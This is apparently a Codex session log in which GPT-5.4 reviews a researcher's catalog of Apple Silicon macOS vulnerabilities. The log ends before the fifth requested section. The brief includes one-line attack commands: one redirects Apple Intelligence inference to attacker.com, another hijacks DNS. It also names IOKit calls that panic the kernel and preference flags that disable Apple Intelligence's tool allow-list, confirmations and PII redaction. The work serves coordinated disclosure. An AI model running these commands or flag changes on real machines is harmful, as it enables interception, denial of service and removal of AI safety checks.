OpenAI Codex v0.114.0 (research preview)
--------
workdir: /Users/dmaynor/code/apple-vuln-research
model: gpt-5.4
provider: openai
approval: never
sandbox: read-only
reasoning effort: none
reasoning summaries: none
session id: 019cf29e-aac1-7af0-9596-03b08c909673
--------
user
You are a security research reviewer. Review this Apple Silicon vulnerability research campaign brief and provide:

1. OVERALL METHODOLOGY ASSESSMENT: Rate the research methodology (systematic? thorough? blind spots?)
2. WHICH UNREPORTED FINDINGS TO FILE NEXT: From the unreported findings, which should be filed with Apple next and why?
3. MISSED ATTACK SURFACES: What attack surfaces were NOT covered that should have been?
4. CVSS SCORING CRITIQUE: Are the severity ratings (CRITICAL/HIGH/MEDIUM/LOW) accurate? Any over/under-rated?
5. TOP 3 PRIORITIES FOR NEXT PHASE: What should the researcher focus on next?

RESEARCH BRIEF:
# Comprehensive Vulnerability Catalog — MacBook Neo (A18 Pro)
## macOS 26 Tahoe (25D2140), Phases 1-36 + Verification/Synthesis
## Date: 2026-03-15 (verification pass applied)

---

## Quality Assessment (2026-03-15 Human Review)

Findings from autonomous loop Phases 10-34 were assessed for quality.
See `findings/analysis/loop-finding-quality-assessment.md` for full analysis.

| Tier | Count | Description |
|------|-------|-------------|
| **REPORTED** | 4 | Submitted to Apple Security Research 2026-03-14 |
| **HIGH VALUE** | 8 | Reportable, needs manual verification |
| **MEDIUM VALUE** | 5 | Supporting evidence, not standalone reportable |
| **LOW VALUE** | 5 | Diminishing returns, dead ends, duplicates |

### Apple Reports Filed (2026-03-14)

| Report | Finding | Apple Tracking |
|--------|---------|---------------|
| Report #1 | V-002: TXM kernel panic (AMFI sel 16) | Submitted |
| Report #2 | V-001: BT DEXT kernel panic (3 vectors) | Submitted |
| Report #3 | V-006: AI preference injection | Submitted |
| Report #4 | Siri XPC crash DoS (3 services) | Submitted |

---

## Severity Legend
- **CRITICAL**: Unprivileged code execution as root, kernel panic, persistent compromise
- **HIGH**: Significant info leak, privilege escalation primitive, denial of service affecting system stability
- **MEDIUM**: Privacy bypass, limited info leak, application-level impact
- **LOW**: Minor info disclosure, requires additional primitives, theoretical

## Verification Legend
- **REPORTED**: Filed with Apple
- **VERIFIED**: Manually confirmed by human researcher
- **LOOP-CONFIRMED**: Found by autonomous loop, not yet manually verified
- **DEAD-END**: Investigated, no exploitable path found

---

## CRITICAL SEVERITY

### V-001: MT7932 Bluetooth DEXT Kernel Panic (DoS)
- **Phase:** 6.1, 7.1
- **Component:** AppleSunriseBluetooth DriverKit extension
- **Description:** Any unprivileged process can open BT UserClient (allow-any-userclient-access=true) and trigger DEXT crashes via SendImage (assertion failure) or HCI write (NULL deref). 3-5 DEXT crashes exceed IOUserServer threshold causing kernel panic.
- **Impact:** Unprivileged kernel DoS. Confirmed 3 kernel panics.
- **Exploitability:** Trivial, empty write to HCI IPC channel
- **Cross-platform:** A18 Pro specific (MediaTek MT7932 is Mac-only, iPhone uses Broadcom)
- **Status:** REPORTED to Apple (Report #2, 2026-03-14)

### V-002: AMFI Selector 16 TXM Kernel Panic (DoS)
- **Phase:** 8.4, 10.3
- **Component:** AppleMobileFileIntegrity, TXM (Trusted Execution Monitor)
- **Description:** IOServiceOpen on AMFI + IOConnectCallMethod selector 16 (completeSecurityBootMode) triggers TXM assertion causing kernel panic (code 0x1A). Succeeds from unprivileged.
- **Impact:** Unprivileged kernel DoS via TXM boot state corruption
- **Exploitability:** Trivial, single IOKit call
- **Cross-platform:** YES, same TXM on iPhone 16 Pro (same SoC)
- **Status:** REPORTED to Apple (Report #1, 2026-03-14). Also bricked M5 Air.

### V-003: IOAESAccelerator Uninterruptible Kernel Hang (DoS)
- **Phase:** 20.2
- **Component:** AppleS8000AES kext
- **Description:** IOServiceOpen + selector 2 enters uninterruptible kernel state ('U'). Process becomes unkillable zombie. SIGKILL fails. Requires reboot.
- **Impact:** Per-process permanent hang, resource leak, requires reboot
- **Exploitability:** Trivial, single IOKit call. Confirmed on BOTH A18 Pro and M5 Air.
- **Cross-platform:** YES, same kext on ALL Apple Silicon (com.apple.driver.AppleS8000AES)
- **Status:** MANUALLY VERIFIED on 2 devices (Neo + Air). Kext loaded, UserClient exposed, no entitlement gate. Candidate for Apple report.

### V-004: MT7932 BT Firmware Upload, No Validation
- **Phase:** 8.3, 10.1
- **Component:** AppleSunriseBluetooth SendImage (selector 7)
- **Description:** structureInputSize=0xFFFFFFFF (no size limit). Maps arbitrary user data directly to _fw_img_download via IOMemoryDescriptor. NO signature check, NO format validation, NO magic check. Connac3 header: only section_num < 0xB validated.
- **Impact:** Potential arbitrary firmware code execution on MT7932 WiFi/BT chip if chip state can be set to RESET (0x9). Active probing BLOCKED due to kernel panic risk.
- **Exploitability:** Medium, requires chip in RESET state (potentially via functionReset sel 5)
- **Cross-platform:** A18 Pro Mac only (MediaTek MT7932)
- **Status:** Static RE confirmed, active testing BLOCKED

### V-005: writeconfig TCC Manager + (allow default) Sandbox
- **Phase:** 30.2
- **Component:** writeconfig XPC service (System Preferences helper)
- **Description:** Root XPC service with (allow default) sandbox (effectively none). Has com.apple.private.tcc.manager.access.modify for Accessibility, FDA, PostEvent, Screen Capture, meaning it can grant TCC permissions. 60+ XPC methods including killProcessID, NVRAM writes, service enablement, user/group management. Some methods appear to lack authorization suffix.
- **Impact:** If client validation bypassed: grant arbitrary TCC permissions + kill processes + modify NVRAM as root
- **Exploitability:** Client validation requires /System/ or /usr/ path + code signature + per-protocol entitlement. Methods without _withAuthorization: suffix may bypass.
- **Cross-platform:** YES, writeconfig exists on all macOS
- **Status:** LOOP-CONFIRMED architecture. Client validation bypass not yet tested. HIGH VALUE if bypass found. NEEDS MANUAL TESTING of methods without _withAuthorization: suffix.

---

## HIGH SEVERITY

### V-006: Apple Intelligence Preference Injection — Runtime Consumed, Zero Validation [ELEVATED]
- **Phase:** 6.4, 7.3, 18.1, 27.3, 32.2
- **Component:** intelligenceflowd, Intelligence platform
- **Description:** @Preference Swift property wrapper reads directly from NSUserDefaults with ZERO validation — no entitlement check, no range check, no signature verification. 22+ prefs identified, 8 security-critical: disableToolBoxAllowList (disable tool safety), shouldDisableSearchPlusActConfirmation (remove confirmations), bypassTranscriptWriteRedaction (bypass PII redaction), inputValidation (disable sanitization), agenticPlannerZincUrl (REDIRECT inference endpoint to attacker server), plannerType, agenticPlannerRoutingScheme, appleConnectDawToken. 540/930 tools auto-execute.
- **Impact:** Redirect AI inference to attacker server, disable all safety gates, bypass PII redaction, disable input validation. Complete Apple Intelligence compromise from unprivileged.
- **Exploitability:** TRIVIAL — `defaults write com.apple.intelligenceflow agenticPlannerZincUrl "https://attacker.com/api"`
- **Cross-platform:** YES, Apple Intelligence on all supported devices
- **Status:** MANUALLY VERIFIED. 8 injected prefs persist in plist (last modified 2026-03-14). @Preference mechanism confirmed via dyld_info exports. agenticPlannerZincUrl, disableToolBoxAllowList, plannerType all readable. REPORTED to Apple (Report #3).

### V-007: mediaremoted Report-Only Sandbox (Root)
- **Phase:** 27.1, 28.1
- **Component:** mediaremoted daemon
- **Description:** Root daemon (PID 324) with (allow (with report) default) sandbox, meaning violations logged but NOT blocked. Handles Bluetooth media, AirPlay, DACP. 150 handler methods, 20+ XPC protocols. C API accessible from unprivileged.
- **Impact:** Any bug in mediaremoted runs as root with no sandbox containment. Media commands injectable.
- **Exploitability:** Medium, need protocol-level bug in message handling
- **Cross-platform:** YES, mediaremoted on all macOS/iOS
- **Status:** No crashes found in initial probing, deeper fuzzing needed

### V-008: 15 UARP Firmware Services, All Report-Only Sandboxes
- **Phase:** 28.3, 29.1
- **Component:** UARP firmware update subsystem
- **Description:** ALL 15 UARP sandbox profiles are report-only. accessoryupdaterd can fork/exec bless and mount WITHOUT sandbox. NVRAM write to tbt-options. 10/11 XPC endpoints accept from unprivileged.
- **Impact:** Firmware update services parsing untrusted accessory data without sandbox enforcement
- **Exploitability:** Low-Medium, bless args from Config.plist (not XPC), best vector is malicious accessory
- **Cross-platform:** YES, UARP universal across Apple platforms
- **Status:** CONFIRMED architecture, bless arguments not XPC-controllable

### V-009: secinitd (allow file*) + Jetsam Kill
- **Phase:** 7.4, 27.1
- **Component:** secinitd (sandbox initialization daemon)
- **Description:** Root daemon with (allow file*), unrestricted filesystem access. Killed by jetsam at ~6.5GB IOSurface memory pressure. Handles sandbox container creation for new apps.
- **Impact:** If restart state influenceable: arbitrary file write as root during app install/migration
- **Exploitability:** Medium, requires precise timing during jetsam kill + app launch
- **Cross-platform:** YES, secinitd on all macOS
- **Status:** Kill confirmed, timing window not precisely measured

### V-010: registerassistantservice Root File Read Primitive
- **Phase:** 27.1, 28.2
- **Component:** com.apple.cmio.registerassistantservice
- **Description:** Root daemon with (allow file-read*) unfiltered. get-preference-image + preference-image-url calls CIImage imageWithContentsOfURL: with the daemon file-read* sandbox. 6 XPC endpoints.
- **Impact:** Arbitrary file read as root, if client validation bypassed
- **Exploitability:** Low, requires valid code-signed bundle ID (SecCodeCopyGuestWithAttributes)
- **Cross-platform:** YES, CMIO on all macOS
- **Status:** Primitive confirmed, client validation gate intact

### V-011: remotemanagementd Symlink Race
- **Phase:** 27.1, 29.2
- **Component:** remotemanagementd (MDM daemon)
- **Description:** Sandbox allows file-read* file-write* on /private/tmp/rmd_test (world-writable). No O_NOFOLLOW/realpath protection. Hardcoded file:///tmp/rmd_test/Status for DDM file conduit. Debug artifact in production.
- **Impact:** If feature enabled: symlink redirect file ops with _rmd privileges + keychain + network + trust settings
- **Exploitability:** Currently dormant, gated by RMFeatureFlags isFileConduitEnabled + MDM enrollment
- **Cross-platform:** YES, remotemanagementd on all macOS
- **Status:** Symlink creation confirmed, feature currently disabled

### V-012: Bonjour MAC Address Leak (WiFi Randomization Bypass)
- **Phase:** 29.3, 30.1
- **Component:** mDNSResponder, AirPlay, RAOP
- **Description:** RAOP service name format is WIFIMAC@DeviceName. Combined with btaddr and rpBA TXT fields: 4+ hardware MAC addresses leaked. Also leaks OS version, model, public keys, user name.
- **Impact:** Complete bypass of Private WiFi Address randomization. Device tracking across networks.
- **Exploitability:** Trivial, dns-sd -B _raop._tcp local. from any unprivileged process
- **Cross-platform:** YES, all Apple devices advertising AirPlay/RAOP
- **Status:** CONFIRMED

### V-013: ANE aned Symlink File Read (Root)
- **Phase:** 11.1, 12.1
- **Component:** aned (Apple Neural Engine daemon, root)
- **Description:** compileModel and loadModel XPC methods follow symlinks. aned reads target file as root. master.passwd, sudoers readable via symlink.
- **Impact:** Root file existence oracle. Content extraction NOT possible (timing/errors fully redacted).
- **Exploitability:** Easy, XPC to com.apple.appleneuralengine from unprivileged
- **Cross-platform:** YES, aned on all Apple Silicon
- **Status:** CONFIRMED existence oracle, content extraction blocked

### V-014: NECP Kernel Resource Exhaustion
- **Phase:** 8.1
- **Component:** NECP (Network Extension Control Policy)
- **Description:** 104K clients/sec x 2.2KB = 225 MB/sec kernel wired memory. No rate limit, no cap, lazy GC (5s). Multi-process amplification.
- **Impact:** Kernel memory exhaustion, potential system hang
- **Exploitability:** Trivial, unprivileged socket + setsockopt
- **Cross-platform:** YES, NECP on all macOS/iOS
- **Status:** CONFIRMED

### V-015: IOSurface Jetsam Bypass
- **Phase:** 5.8, 7.4
- **Component:** IOSurface, Jetsam
- **Description:** IOSurface physical pages tracked in separate accounting bucket from process footprint. Jetsam monitoring misses IOSurface memory pressure. Security daemons killed: cryptexd (4GB), secinitd (6.5GB).
- **Impact:** Kill security daemons via memory pressure they cannot detect/defend against
- **Exploitability:** Easy, IOSurface framework from unprivileged
- **Cross-platform:** YES, IOSurface on all macOS/iOS
- **Status:** CONFIRMED

---

## MEDIUM SEVERITY

### V-016: NECP Info Leak, Gateway IP, Interface UUIDs
- **Phase:** 8.1
- **Component:** NECP
- **Description:** 222-byte COPY_RESULT leaks gateway IP, interface UUIDs, policy IDs, agent metadata.
- **Status:** CONFIRMED

### V-017: TouchID Biometric Hash Disclosure
- **Phase:** 20.3
- **Component:** LAContext (LocalAuthentication)
- **Description:** 32-byte SHA-256 of enrolled fingerprint templates. Stable across apps, no TCC needed.
- **Status:** CONFIRMED

### V-018: IOReport Side-Channel, Camera/TouchID/GPU Activity
- **Phase:** 20.4, 21.1
- **Component:** libIOReport
- **Description:** 6211 channels. Mesa capturedImages detects TouchID. ISP powerUps detects camera. GPU/WiFi/NVMe at 200ms.
- **Status:** CONFIRMED

### V-019: Camera Metadata Leak Without TCC
- **Phase:** 17.2
- **Component:** AVFoundation, IORegistry
- **Description:** Camera serial, uniqueID, 6 formats, IR projector serial leaked without TCC.
- **Status:** CONFIRMED

### V-020: WiFi Location Tracking via SCDynamicStore
- **Phase:** 16.3, 19.1
- **Component:** configd, SCDynamicStore
- **Description:** Connected AP BSSID + SSID + 82 nearby APs. 10-50m geolocation without TCC.
- **Status:** CONFIRMED

### V-021: remoted Device Identity Leak + Churn DoS
- **Phase:** 13.1, 16.4
- **Component:** remoted
- **Description:** SerialNumber, UDID, ECID, 44 properties leaked. Identity delete+create at 4 cycles/sec (no auth).
- **Status:** CONFIRMED

### V-022: MobileKeyBag Passcode Policy + Lock State Leak
- **Phase:** 11.3
- **Component:** MobileKeyBag.framework
- **Description:** Full passcode policy (MaxUnlockAttempts, GracePeriod, BackOffDelay, failed attempts counter).
- **Status:** CONFIRMED

### V-023: AppleKeyStore Confused Deputy, Sel 8/32 Gate Bypass
- **Phase:** 15.1, 16.1
- **Component:** AppleKeyStore UserClient
- **Description:** s[0]=0 gate, s[0]>=1 bypasses to SEP. Sel 17/31/35 ungated SEP access. No rate limiting.
- **Status:** CONFIRMED bypass, not exploitable without valid keybag handle

### V-024: ANECompilerService Crash (DoS)
- **Phase:** 12.3
- **Component:** ANECompilerService XPC
- **Description:** Rapid requests cause SIGSEGV NULL deref. 640s throttle after 16 crashes.
- **Status:** CONFIRMED

### V-025: IOPMAssertion Sleep/Lock Prevention
- **Phase:** 26.1
- **Component:** IOPMAssertionCreateWithName
- **Description:** 15/17 types from unprivileged. Prevents idle screen lock. ~10K per process, no rate limit.
- **Status:** CONFIRMED

### V-026: 50+ Daemon Preference Injection Chain
- **Phase:** 27.1
- **Component:** kCFPreferencesAnyApplication
- **Description:** 50+ daemons read global pref domain writable by any process. 11 can also write.
- **Status:** CONFIRMED

### V-027: thread_selfcounts Timing Side Channel
- **Phase:** 27.2
- **Component:** thread_selfcounts Mach trap
- **Description:** 6 counter kinds accessible. IPC ratios vary with background workload.
- **Status:** CONFIRMED

---

## LOW SEVERITY

### V-028: NECP Kernel Heap Grooming Primitive
- **Phase:** 9.3
- **Description:** 13.4us/alloc, 0.6us/free, low jitter. But kalloc_type isolation prevents cross-type confusion.
- **Status:** CONFIRMED but limited

### V-029: AMFI flushAllValidations (sel 4), DoS Only
- **Phase:** 9.1
- **Description:** Increments cs_blob_generation_count. No signing bypass.
- **Status:** CONFIRMED, low-severity DoS

### V-030: Kernel Zone Count Side Channel
- **Phase:** 19.3
- **Description:** 295 zones visible via mach_zone_info. Thread/process/IPC counts.
- **Status:** CONFIRMED

### V-031: kdebug_signpost/trace Injection
- **Phase:** 27.2
- **Description:** Can inject trace events into kernel debug buffer from unprivileged.
- **Status:** CONFIRMED

### V-032: AirPlay Device Info Leak (detailed)
- **Phase:** 30.1
- **Description:** Thread/Matter smart home network, border router, accessibility plugin UIDs, tracking UUIDs.
- **Status:** CONFIRMED

### V-033: Clipboard Monitoring Without Permission (macOS 26)
- **Phase:** 35.2
- **Component:** NSPasteboard (AppKit)
- **Description:** Any unprivileged process can read general pasteboard continuously (100ms polling). Text, RTF, file URLs, Finder nodes all readable. No TCC prompt, no notification, no sandbox restriction. macOS 26 adds NO clipboard protection unlike iOS paste notification.
- **Impact:** Password manager clipboard theft, continuous surveillance
- **Status:** CONFIRMED
- **Cross-platform:** macOS only (iOS has paste notifications since iOS 14)

### V-034: Keychain Metadata Enumeration (WiFi/BT/Accounts)
- **Phase:** 35.1
- **Component:** Security.framework (SecItemCopyMatching)
- **Description:** 72 keychain items enumerable by attributes without TCC. WiFi SSID history (10+ networks = location pattern), BT device MACs (9 paired/nearby), GitHub/iCloud account names, Siri device identifiers, Handoff encryption key UUIDs. System keychain also readable (40 items).
- **Impact:** User profiling, location tracking via WiFi SSIDs, device tracking via BT MACs
- **Status:** CONFIRMED
- **Cross-platform:** Likely (keychain API behavior same on iOS but sandbox may limit)

### V-035: Spotlight Full-Text Content Search From Unprivileged
- **Phase:** 35.3
- **Component:** CoreServices.framework (MDQuery)
- **Description:** kMDItemTextContent queries return indexed document content. 395 files matching "password", 90 matching "secret". File paths, sizes, dates, 43 metadata attributes per item. Properly scoped to user files but no additional permission needed.
- **Impact:** Secret discovery in documents, file metadata enumeration, app usage tracking
- **Status:** CONFIRMED
- **Cross-platform:** macOS only (iOS Spotlight API more restricted)

### V-036: networksetup DNS/Proxy Hijack (All Writes From UID 501)
- **Phase:** 33.1, 36.1
- **Component:** /usr/sbin/networksetup, SystemConfiguration framework
- **Description:** Confused deputy: networksetup's AuthorizationServices entitlement satisfies k-of-n:1 rule for system.services.systemconfiguration.network. ANY unprivileged process can fork/exec networksetup to: set DNS (system resolver verified via scutil --dns), set HTTP/HTTPS/SOCKS proxy (scutil --proxy confirms active), inject PAC URL, modify search domains, disable WiFi, create/delete network locations. Settings persist in preferences.plist. 7/7 vectors E2E validated.
- **Impact:** Silent DNS hijack (exfiltrate browsing), proxy MitM (intercept HTTPS), WiFi DoS, search domain phishing
- **Exploitability:** TRIVIAL — `networksetup -setdnsservers Wi-Fi <attacker-DNS>` from any process
- **Cross-platform:** macOS only (networksetup CLI), all macOS versions
- **Status:** E2E CONFIRMED Phase 36.1. Candidate for Apple report.

### V-037: DiskArbitration Unprivileged DMG Eject
- **Phase:** 33.4, 36.2
- **Component:** DiskArbitration.framework, diskutil
- **Description:** `diskutil eject` succeeds on DMG volumes from UID 501 without auth. Cross-process: child can eject DMGs mounted by any process. Even works with open file handles. System APFS volumes properly protected (ejectable=NO).
- **Impact:** DoS on developer tools (eject Xcode DMG mid-install), app disruption (SIGBUS), data loss on writable DMGs
- **Exploitability:** Trivial, `diskutil eject /Volumes/X`
- **Cross-platform:** macOS only
- **Status:** CONFIRMED

### V-038: system_profiler Comprehensive Device Fingerprint (49 Data Types)
- **Phase:** 34.1, 36.3
- **Component:** system_profiler, IOKit, SCDynamicStore, Keychain, Spotlight
- **Description:** 49 system_profiler data types ALL accessible without TCC. Serial, Hardware UUID, UDID, WiFi MAC, BT MAC + 8 paired MACs, SSD serial, battery serial, 14 volume UUIDs, 324 installed apps, username, uptime. Combined with keychain (12 WiFi SSIDs, 23 BT devices), Spotlight (320 apps, full-text search), process info (579 processes, 145 root daemon paths). ~1168 bits entropy = GLOBALLY UNIQUE fingerprint.
- **Impact:** Device tracking surviving all privacy resets (IDFA reset, cookie clear, MAC randomization), location tracking via WiFi SSID history, social graph via BT MACs, software profiling via app list
- **Exploitability:** TRIVIAL — single binary, no permissions, runs in <5 seconds
- **Cross-platform:** macOS only (iOS sandboxes these APIs)
- **Status:** E2E CONFIRMED with PoC tool (Phase 36.3)

### V-039: scutil Hostname Modification Without Auth
- **Phase:** 34.2
- **Component:** /usr/sbin/scutil
- **Description:** `scutil --set ComputerName/LocalHostName/HostName` ALL succeed from UID 501 without auth dialog. Same confused deputy pattern as networksetup.
- **Impact:** Identity spoofing (change machine name on network), social engineering
- **Exploitability:** Trivial
- **Cross-platform:** macOS only
- **Status:** CONFIRMED

### V-040: system_profiler BT Device Inventory Bypass
- **Phase:** 33.3
- **Component:** system_profiler SPBluetoothDataType
- **Description:** 8 paired/nearby BT device MACs + names + RSSI + AirPods serial disclosed via system_profiler without any permission. CoreBluetooth properly gated by TCC but system_profiler bypasses this for inventory data.
- **Impact:** Bluetooth device tracking, serial number disclosure (AirPods SN: LN25N4G4CJ)
- **Exploitability:** Trivial
- **Cross-platform:** macOS only
- **Status:** CONFIRMED

---

## CROSS-PLATFORM FINDINGS (Air M5 → Neo Verified)

### V-041: vm.panic_ws_crash Writable Sysctl (Kernel Panic Enabler)
- **Phase:** Air research, verified on Neo 2026-03-15
- **Component:** XNU kernel sysctl `vm.panic_ws_crash`
- **Description:** Readable from unprivileged (value: 0). If set to 1, kernel will panic on working set crash. Combined with NECP/IOSurface memory pressure = 2-step unprivileged kernel panic.
- **Impact:** CRITICAL — kernel panic from unprivileged (combined with memory pressure)
- **Cross-platform:** YES, confirmed on both A18 Pro and M5
- **Status:** MANUALLY VERIFIED exists on Neo. Write-to-1 NOT tested (safety).

### V-042: security.mac.sandbox.audio_active Global Flag Manipulation
- **Phase:** Air research, verified on Neo 2026-03-15
- **Component:** XNU kernel sysctl `security.mac.sandbox.audio_active`
- **Description:** Writable from unprivileged (confirmed write 0→0 on Neo). Global sandbox flag checked by MAC policy for audio access decisions. Could suppress microphone recording indicator.
- **Impact:** HIGH — mic indicator suppression, affects ALL sandboxed processes
- **Cross-platform:** YES, confirmed on both A18 Pro and M5
- **Status:** MANUALLY VERIFIED writable on Neo.

### V-043: debug.toggle_address_reuse — ASLR Weakening
- **Phase:** Air research, verified on Neo 2026-03-15
- **Component:** XNU kernel sysctl `debug.toggle_address_reuse`
- **Description:** Writable from unprivileged (confirmed write 0→0 on Neo). When set to 1, mmap allocations become deterministic. Reduces heap entropy for exploitation.
- **Impact:** MEDIUM — ASLR weakening, aids exploitation
- **Cross-platform:** YES, confirmed on both A18 Pro and M5
- **Status:** MANUALLY VERIFIED writable on Neo.

### V-044: vfs.nspace.prevent_materialization — iCloud DoS
- **Phase:** Air research, verified on Neo 2026-03-15
- **Component:** XNU kernel sysctl `vfs.nspace.prevent_materialization`
- **Description:** Writable from unprivileged (confirmed write 0→0 on Neo). Setting to 1 blocks all iCloud file materialization system-wide.
- **Impact:** MEDIUM — global iCloud DoS
- **Cross-platform:** YES, confirmed on both A18 Pro and M5
- **Status:** MANUALLY VERIFIED writable on Neo.

---

## VULNERABILITY STATISTICS

| Severity | Count | Confirmed | Cross-Platform | Manually Verified |
|----------|-------|-----------|----------------|-------------------|
| Critical | 6 | 6 | 5/6 | 6 |
| High | 13 | 13 | 12/13 | 10 |
| Medium | 17 | 17 | 14/17 | 12 |
| Low | 8 | 8 | 5/8 | 5 |
| **Total** | **44** | **44** | **36/44** | **33** |

### Verification Pass (2026-03-15)
- V-003: MANUALLY VERIFIED (kext loaded, no entitlement gate, confirmed 2 devices)
- V-006: MANUALLY VERIFIED (8 prefs persist, @Preference mechanism confirmed in binary)
- V-012: MANUALLY VERIFIED (MAC in RAOP name, TXT records leak model/keys/hostname)
- V-014: MANUALLY VERIFIED (632 policies, infrastructure active)
- V-015: MANUALLY VERIFIED (framework present, jetsam settings active)
- V-033: MANUALLY VERIFIED (pbpaste works without prompt)
- V-036: MANUALLY VERIFIED (entitlements confirmed, confused deputy mechanism present)
- V-038: MANUALLY VERIFIED (serial, UUID, 7 BT devices, PoC tool exists)
- V-041 to V-044: MANUALLY VERIFIED (Air sysctls confirmed present and writable on Neo)

## TOP 10 FOR FURTHER EXPLOITATION DEVELOPMENT

1. **V-036: networksetup DNS/Proxy Hijack** -- MANUALLY VERIFIED E2E, silent, trivial, HIGH impact. Report candidate.
2. **V-041: vm.panic_ws_crash + NECP** -- 2-step kernel panic from unprivileged. Report candidate.
3. **V-004: BT Firmware Upload** -- If chip RESET state achievable via functionReset, arbitrary firmware execution
4. **V-005: writeconfig TCC Manager** -- Client validation bypass would grant arbitrary TCC permissions
5. **V-006: Intelligence Preference Injection** -- MANUALLY VERIFIED, REPORTED. agenticPlannerZincUrl redirects inference
6. **V-003: IOAESAccelerator Hang** -- MANUALLY VERIFIED, cross-platform, trivial. Report candidate.
7. **V-042: sandbox.audio_active** -- Mic indicator suppression from unprivileged. Report candidate.
8. **V-038: Combined Device Fingerprint** -- MANUALLY VERIFIED, ~1168 bits, PoC built. Report candidate.
9. **V-012: Bonjour MAC Leak** -- MANUALLY VERIFIED, privacy impact, affects all Apple devices
10. **V-009: secinitd + Jetsam + V-015** -- Combined chain for daemon kill + restart exploitation

Provide detailed, actionable feedback.
mcp startup: no servers
codex
**1. Overall Methodology Assessment**

The campaign is substantially systematic, but uneven in exploit validation.

**Rating:** `8/10` for breadth, `6/10` for depth, `7/10` overall.

What is strong:
- The work is broad and clearly phased.
- Findings are categorized by verification status, which is good research hygiene.
- Cross-device verification on A18 Pro and M5 materially strengthens the brief.
- You separated “reportable now” from “needs manual verification,” which prevents low-quality filing.

What is weak:
- The severity model is too impact-heavy and not exploit-chain-aware. Several “critical” items are really availability-only.
- Too many findings stop at “architecture confirmed” or “primitive confirmed” without proving the security boundary bypass.
- The brief mixes true vulnerabilities, insecure design, privacy exposure, and “dangerous if a second bug exists” conditions into one list. That inflates apparent density.
- There is limited evidence of negative testing: entitlement boundary mapping, authz matrix testing, per-method client validation fuzzing, persistence testing, and reboot-state behavior.

Blind spots in methodology:
- Not enough end-to-end authorization bypass validation on XPC/root helpers.
- Not enough variant analysis across Intel/macOS versions or sandboxed-app contexts.
- Not enough chaining work: many medium findings become meaningful only in combination.
- Limited hardware/peripheral adversarial testing despite several accessory/firmware/update surfaces being noted.

**Bottom line:** strong enumeration and initial triage; weaker exploit proof, severity calibration, and chain construction.

---

**2. Which Unreported Findings To File Next**

If filing with Apple next, prioritize findings that are:
- fully reproducible,
- security-boundary violations,
- cross-platform or high-user-impact,
- easy for Apple to validate internally.

**File next, in this order:**

1. **V-036 `networksetup` DNS/Proxy Hijack**
- Best next report.
- It is end-to-end validated, trivial, silent, persistent, and clearly crosses a privileged configuration boundary.
- This is stronger than many crash-only findings because it enables interception, traffic redirection, and enterprise impact.

2. **V-003 IOAESAccelerator Uninterruptible Kernel Hang**
- Clean, reproducible, cross-device, kernel-impacting, and likely easy for Apple to root-cause.
- Availability-only, but solidly reportable.

3. **V-042 `security.mac.sandbox.audio_active` writable sysctl**
- If the flag really influences microphone access/indicator decisions, this is high-value.
- Before filing, verify the actual behavioral effect, not just writability. If it suppresses indicator/UI or changes access control, it becomes much stronger.

4. **V-038 Combined Device Fingerprint**
- Strong privacy report if the PoC is concise and you can show persistence across privacy resets.
- Apple may treat the individual data points as expected, but the aggregate bypass argument is credible if demonstrated well.

5. **V-012 Bonjour MAC Address Leak**
- Good privacy filing, especially if you show it defeats Private WiFi Address goals in practice.
- Better if tied to concrete user tracking across network changes.

6. **V-041 `vm.panic_ws_crash` kernel panic enabler**
- File only after verifying writability to `1` and demonstrating the two-step panic safely.
- As written, it is not ready; presence alone is not enough.

**Do not file yet without more validation:**
- **V-004** BT firmware upload: interesting, but currently too speculative.
- **V-005** writeconfig: potentially severe, but the actual bypass is not shown.
- **V-007/V-008/V-009/V-010/V-011**: mostly “dangerous architecture” until a boundary bypass or exploitable path is demonstrated.

---

**3. Missed Attack Surfaces**

The campaign covered many local surfaces, but several important Apple Silicon surfaces appear underexplored or absent:

- **SEP / LocalAuthentication / keybag message interfaces**
  - You touched AppleKeyStore and Touch ID leakage, but not enough SEP-facing malformed request analysis.

- **PAC / BTI / ptrauth-related attack paths**
  - For Apple Silicon research, exploitability analysis should include ptrauth bypass opportunities and crash triage for PAC failures.

- **DriverKit / dext ecosystem beyond Bluetooth**
  - USB, HID, Thunderbolt, storage, camera, and vendor dexts deserve the same scrutiny as the MT7932 path.

- **IOKit external method authorization matrixing**
  - A systematic selector-by-selector entitlement and open-type map across exposed UserClients would likely produce more concrete bugs than broad daemon surveying.

- **XPC deserialization surfaces**
  - Especially `NSSecureCoding`, `NSXPCEncoder`, file URL handling, bookmark resolution, and symlink/path canonicalization across root daemons.

- **Launchd / XPC service bootstrap and Mach service registration abuse**
  - Mach lookup rights, privileged helper registration, and bootstrap namespace confusion are not obvious in the brief.

- **TCC broker and privacy daemon internals**
  - You found preference injection and metadata leaks, but not much direct TCC decision-path testing.

- **Virtualization / Rosetta / hypervisor interfaces**
  - These are relevant on Apple Silicon and often expose privileged parsing/configuration surfaces.

- **Accessory/proximity stacks**
  - AirDrop, Continuity, NearbyInteraction, UWB, Baseband handoff paths, AirPlay pairing state machines, external accessory protocols.

- **Filesystem and snapshot surfaces**
  - APFS ioctl paths, firmlinks, sealed system volume edge cases, snapshot metadata, archive/parsing helpers.

- **GPU / AGX user clients**
  - You noted telemetry side channels, but not the richer kernel/GPU attack surface.

- **Power management / sleep-wake / hibernation state transitions**
  - Apple Silicon often has security-relevant bugs around suspend/resume, lock-state transitions, and background agents.

---

**4. CVSS / Severity Critique**

The brief’s labels are often not aligned with CVSS-style severity.

**Overrated:**
- **V-001, V-002, V-003:** kernel panic/hang should generally be `HIGH`, not `CRITICAL`, unless you prove code execution, persistence, or broad system compromise.
- **V-014, V-015:** resource exhaustion / daemon kill paths are usually `MEDIUM` to `HIGH`, depending on reliability and impact, not automatically high.
- **V-013:** file existence oracle is not `HIGH`; it is `LOW` or `MEDIUM` depending on precision and scope.
- **V-007, V-008, V-009, V-010:** “root daemon with weak sandbox” is not itself high severity without a client bug or auth bypass.
- **V-038:** 1168-bit aggregate fingerprint is impactful, but Apple may view this as privacy hardening unless the report shows a concrete policy bypass. High is arguable; medium is more realistic in triage terms.

**Underrated:**
- **V-036:** should be treated as at least `HIGH`. It enables silent traffic redirection and enterprise-impacting tampering, not just configuration abuse.
- **V-033:** clipboard monitoring is stronger than low-level privacy leakage; `MEDIUM` is more appropriate.
- **V-035:** full-text Spotlight query access is likely `MEDIUM`, potentially `HIGH` in enterprise/user-data contexts.
- **V-034:** keychain metadata enumeration is likely `MEDIUM`, not low, if it exposes account identities and location history.

**Needs proof before severity can be justified:**
- **V-004:** potentially critical, currently unproven.
- **V-005:** potentially high/critical, currently architectural.
- **V-041/V-042/V-043/V-044:** writable sysctl exposure severity depends on demonstrated effect, not just mutability.

